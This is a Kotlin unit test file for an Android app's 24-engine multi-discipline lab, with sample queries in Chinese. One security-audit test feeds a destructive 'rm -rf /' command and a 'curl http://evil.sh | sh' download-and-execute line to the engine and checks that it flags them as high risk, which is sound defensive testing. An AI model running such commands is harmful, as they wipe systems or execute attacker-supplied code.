package com.shadow.allthings

import com.shadow.allthings.core.CapabilityGuard
import com.shadow.allthings.core.CapabilityProbe
import com.shadow.allthings.core.CapabilityRegistry
import com.shadow.allthings.data.KnowledgeLibrary
import com.shadow.allthings.lab.LabCategory
import com.shadow.allthings.lab.OmniDisciplineLab
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

/** v1.16.5-ultra 第 33 卡 · 全学科智能实验室（OmniDisciplineLab 24 学科引擎）单测。 */
class Ultra1165Test {

    @Test
    fun `24 门引擎数量索引分类与七大知识库映射完整`() {
        assertEquals(24, OmniDisciplineLab.engines.size)
        assertEquals(24, OmniDisciplineLab.engines.map { it.id }.distinct().size)
        assertEquals((1..24).toList(), OmniDisciplineLab.engines.map { it.index })
        assertEquals(24, OmniDisciplineLab.engines.map { it.name }.distinct().size)

        val byCategory = OmniDisciplineLab.engines.groupBy { it.category }
        assertEquals(7, byCategory[LabCategory.SCIENCE]?.size)
        assertEquals(5, byCategory[LabCategory.LIFE_LAW]?.size)
        assertEquals(4, byCategory[LabCategory.PROGRAMMING]?.size)
        assertEquals(2, byCategory[LabCategory.SECURITY]?.size)
        assertEquals(2, byCategory[LabCategory.GAME]?.size)
        assertEquals(2, byCategory[LabCategory.TROUBLESHOOTING]?.size)
        assertEquals(2, byCategory[LabCategory.WORK]?.size)

        // 七大分类与七大知识库一一对应且每个库都有引擎
        assertEquals(7, LabCategory.entries.map { it.library }.distinct().size)
        assertEquals(7, KnowledgeLibrary.entries.size)
        KnowledgeLibrary.entries.forEach { lib ->
            assertTrue("知识库 ${lib.name} 无实验室入口", OmniDisciplineLab.enginesFor(lib).isNotEmpty())
        }
        assertEquals(7, OmniDisciplineLab.enginesFor(KnowledgeLibrary.ENCYCLOPEDIA).size)
        assertEquals(5, OmniDisciplineLab.enginesFor(KnowledgeLibrary.REALITY).size)
        assertEquals(4, OmniDisciplineLab.enginesFor(KnowledgeLibrary.PROGRAMMING).size)
        assertEquals(2, OmniDisciplineLab.enginesFor(KnowledgeLibrary.SECURITY).size)
        assertEquals(2, OmniDisciplineLab.enginesFor(KnowledgeLibrary.GAME).size)
        assertEquals(2, OmniDisciplineLab.enginesFor(KnowledgeLibrary.TROUBLESHOOTING).size)
        assertEquals(2, OmniDisciplineLab.enginesFor(KnowledgeLibrary.WORK).size)
        assertNull(OmniDisciplineLab.find("not_exist_engine"))
    }

    @Test
    fun `第 33 张能力卡已注册且探针分支就绪`() {
        val card = CapabilityRegistry.find("discipline_lab")
        assertNotNull(card)
        assertEquals(33, card!!.index)
        assertEquals(35, CapabilityRegistry.all.size)
        assertEquals(35, CapabilityRegistry.all.count { it.group == com.shadow.allthings.core.CapabilityGroup.CORE } +
            CapabilityRegistry.all.count { it.group == com.shadow.allthings.core.CapabilityGroup.BLACK_TECH })
        assertTrue(card.defaultOn)
        assertTrue(card.title.contains("全学科智能实验室"))
        assertTrue(card.title.contains("24 学科引擎"))
    }

    @Test
    fun `全部 24 门引擎示例题均在端侧沙箱真实运算通过`() {
        val failed = ArrayList<String>()
        OmniDisciplineLab.engines.forEach { engine ->
            val r = OmniDisciplineLab.solve(engine.sampleQuery, engine.id)
            if (!r.ok || r.output.isBlank()) failed.add("${engine.index}.${engine.name}: ${r.error}")
            assertTrue("${engine.name} 沙箱外壳异常", r.harness == "QuickJS" || r.harness == "Rhino-JS" || r.harness == "CAS-Kotlin")
        }
        assertTrue("以下引擎失败：$failed", failed.isEmpty())
        assertEquals(24, OmniDisciplineLab.engines.count {
            val r = OmniDisciplineLab.solve(it.sampleQuery, it.id)
            r.ok && r.output.isNotBlank()
        })
    }

    @Test
    fun `科学人文 7 门学科引擎输出正确`() {
        val math = OmniDisciplineLab.solve("求导数 x^3 在 x=2 的导数值", "math_symbolic")
        assertTrue(math.ok && math.output.contains("12.0000"))

        val physics = OmniDisciplineLab.solve("初速度 10 加速度 2 时间 3 求位移和末速度", "physics_sim")
        assertTrue(physics.ok && physics.output.contains("39.000"))

        val chem = OmniDisciplineLab.solve("配平化学方程式 H2 + O2 = H2O 并计算 H2O 分子量", "chem_balance")
        assertTrue(chem.ok && chem.output.contains("2H2 + O2 = 2H2O") && chem.output.contains("18.02"))

        val bio = OmniDisciplineLab.solve("DNA 序列 ATGGCCTAA 翻译成氨基酸并算 GC 含量", "bio_genetics")
        assertTrue(bio.ok && bio.output.contains("M-A-*") && bio.output.contains("44.4%"))

        val astro = OmniDisciplineLab.solve("经纬度 39.9 116.4 到 31.2 121.5 的大圆距离", "astro_geo")
        assertTrue(astro.ok && astro.output.contains("km") && astro.output.contains("107"))

        val hist = OmniDisciplineLab.solve("历史时间轴 1840 鸦片战争 1949 新中国成立 2024 现代化", "history_language")
        assertTrue(hist.ok && hist.output.contains("1840") && hist.output.contains("1949") && hist.output.contains("2024"))

        val logic = OmniDisciplineLab.solve("三段论 所有人都会死，苏格拉底是人，所以苏格拉底会死", "philosophy_logic")
        assertTrue(logic.ok && logic.output.contains("有效") && logic.output.contains("恒真"))
    }

    @Test
    fun `生活法规 5 门学科引擎输出正确`() {
        val law = OmniDisciplineLab.solve(
            "合同 违约金 10000 实际损失 3000 概不退款 最终解释权 诉讼时效 3 年", "law_contract"
        )
        assertTrue(law.ok && law.output.contains("2 条") && law.output.contains("调减") && law.output.contains("3900.00"))

        val econ = OmniDisciplineLab.solve("复利 本金 10000 年利率 0.05 年数 10", "econ_finance")
        assertTrue(econ.ok && econ.output.contains("16288.95"))

        val med = OmniDisciplineLab.solve("血压 150 90 血糖 7.8 心率 110 服用阿司匹林 华法林", "medical_health")
        assertTrue(med.ok && med.output.contains("血压偏高") && med.output.contains("遵医嘱"))

        val psych = OmniDisciplineLab.solve("我总是舍不得放弃已经投入的项目，这是什么心理偏差", "psych_behavior")
        assertTrue(psych.ok && psych.output.contains("沉没成本偏误"))

        val social = OmniDisciplineLab.solve("工资 10000 五险一金 个税 到手多少", "social_policy")
        assertTrue(social.ok && social.output.contains("800.00") && social.output.contains("到手") && social.output.contains("8135.00"))
    }

    @Test
    fun `编程架构 4 门学科引擎输出正确`() {
        val algo = OmniDisciplineLab.solve("for循环嵌套两层 数据规模 n=1024 算法复杂度", "algo_complexity")
        assertTrue(algo.ok && algo.output.contains("O(n^2)") && algo.output.contains("1.049e+6"))

        val soft = OmniDisciplineLab.solve("造物 项目 图书管理系统 生成多文件工程骨架", "software_engineering")
        assertTrue(soft.ok && soft.output.contains("工程骨架") && soft.output.contains("校验(主入口/核心/测试)=true") && soft.output.contains("图书管理系统"))

        val sql = OmniDisciplineLab.solve("SELECT * FROM users WHERE age > 18 ORDER BY id 诊断SQL", "db_sql_diag")
        assertTrue(sql.ok && sql.output.contains("CREATE INDEX") && sql.output.contains("SELECT *"))

        val hw = OmniDisciplineLab.solve("分压电路 R1=1000 R2=2000 Vin=5 计算输出电压", "hardware_embedded")
        assertTrue(hw.ok && hw.output.contains("3.3333"))
    }

    @Test
    fun `网络安全与游戏策略 4 门学科引擎输出正确`() {
        val crypto = OmniDisciplineLab.solve("Base64 解码 aGVsbG8= 并检测密钥强度 P@ssw0rd123!", "crypto_encoding")
        assertTrue(crypto.ok && crypto.output.contains("hello") && crypto.output.contains("强"))

        val audit = OmniDisciplineLab.solve(
            "安全审计 rm -rf / 和 curl http://evil.sh | sh 以及 http://192.168.1.1/login", "security_audit"
        )
        assertTrue(audit.ok && audit.output.contains("删库") && audit.output.contains("高危"))

        val game = OmniDisciplineLab.solve("囚徒困境 合作 背叛 模拟 2000 次 胜率", "game_theory")
        assertTrue(game.ok && game.output.contains("纳什均衡") && game.output.contains("2000 轮"))

        val numeric = OmniDisciplineLab.solve("攻击 100 暴击率 0.5 暴击伤害 2 冷却 8 时长 30", "game_numeric")
        assertTrue(numeric.ok && numeric.output.contains("200.00") && numeric.output.contains("4 次"))
    }

    @Test
    fun `排障体系与工作经验 4 门学科引擎输出正确`() {
        val fta = OmniDisciplineLab.solve("无法联网 故障树 路由故障 0.1 光猫故障 0.2 DNS故障 0.05", "fta_root_cause")
        assertTrue(fta.ok && fta.output.contains("光猫故障") && fta.output.contains("优先排查：光猫故障"))

        val log = OmniDisciplineLab.solve("日志报错 Permission denied: /data/app/config.xml", "log_diagnosis")
        assertTrue(log.ok && log.output.contains("权限不足") && log.output.contains("chmod"))

        val finance = OmniDisciplineLab.solve(
            "收入 100000 成本 60000 费用 15000 产品A=30000 产品B=20000 数据透视", "business_finance"
        )
        assertTrue(finance.ok && finance.output.contains("25000.00") && finance.output.contains("25.00%"))

        val pm = OmniDisciplineLab.solve("项目管理 甘特图 A=3 B=5 C=2 D=4 关键路径", "project_management")
        assertTrue(pm.ok && pm.output.contains("A→B→D") && pm.output.contains("12 天"))
    }

    @Test
    fun `自动意图路由命中对应学科引擎`() {
        assertEquals("math_symbolic", OmniDisciplineLab.route("求导数 x^3 在 x=2 的导数值")?.id)
        assertEquals("law_contract", OmniDisciplineLab.route("帮我看看这份合同有没有违约金霸王条款")?.id)
        assertEquals("db_sql_diag", OmniDisciplineLab.route("SELECT * FROM users WHERE age > 18 诊断SQL")?.id)
        assertEquals("fta_root_cause", OmniDisciplineLab.route("无法联网 故障树 根因反推")?.id)
        assertEquals("project_management", OmniDisciplineLab.route("项目管理 甘特图 关键路径排期")?.id)
        assertEquals("medical_health", OmniDisciplineLab.route("血压 150 90 用药禁忌")?.id)
        assertNull(OmniDisciplineLab.route("你好"))
        assertNull(OmniDisciplineLab.route("a"))

        // 不指定引擎时 solve 也走自动路由
        val auto = OmniDisciplineLab.solve("复利 本金 10000 年利率 0.05 年数 10")
        assertTrue(auto.ok)
        assertEquals("econ_finance", auto.engine.id)
    }

    @Test
    fun `CapabilityGuard 关闭时真正拦截且恢复后可用`() {
        try {
            CapabilityGuard.override("discipline_lab", false)
            val blocked = OmniDisciplineLab.solve("求导数 x^3 在 x=2 的导数值", "math_symbolic")
            assertFalse(blocked.ok)
            assertEquals("guard", blocked.harness)
            assertTrue(blocked.error.contains("CapabilityGuard"))
            assertTrue(blocked.output.isBlank())
        } finally {
            CapabilityGuard.override("discipline_lab", null)
        }
        val restored = OmniDisciplineLab.solve("求导数 x^3 在 x=2 的导数值", "math_symbolic")
        assertTrue(restored.ok)
    }

    @Test
    fun `真实探针逐一跑通 24 门引擎`() {
        val (ok, detail) = OmniDisciplineLab.probeAll()
        assertTrue("探针失败：$detail", ok)
        assertTrue(detail.contains("24/24"))
        val probe = CapabilityProbe.test("discipline_lab", android.content.ContextWrapper(null), com.shadow.allthings.core.ShadowRuntime(android.content.ContextWrapper(null)))
        assertTrue(probe.ok)
        assertTrue(probe.detail.contains("24/24"))
    }
}
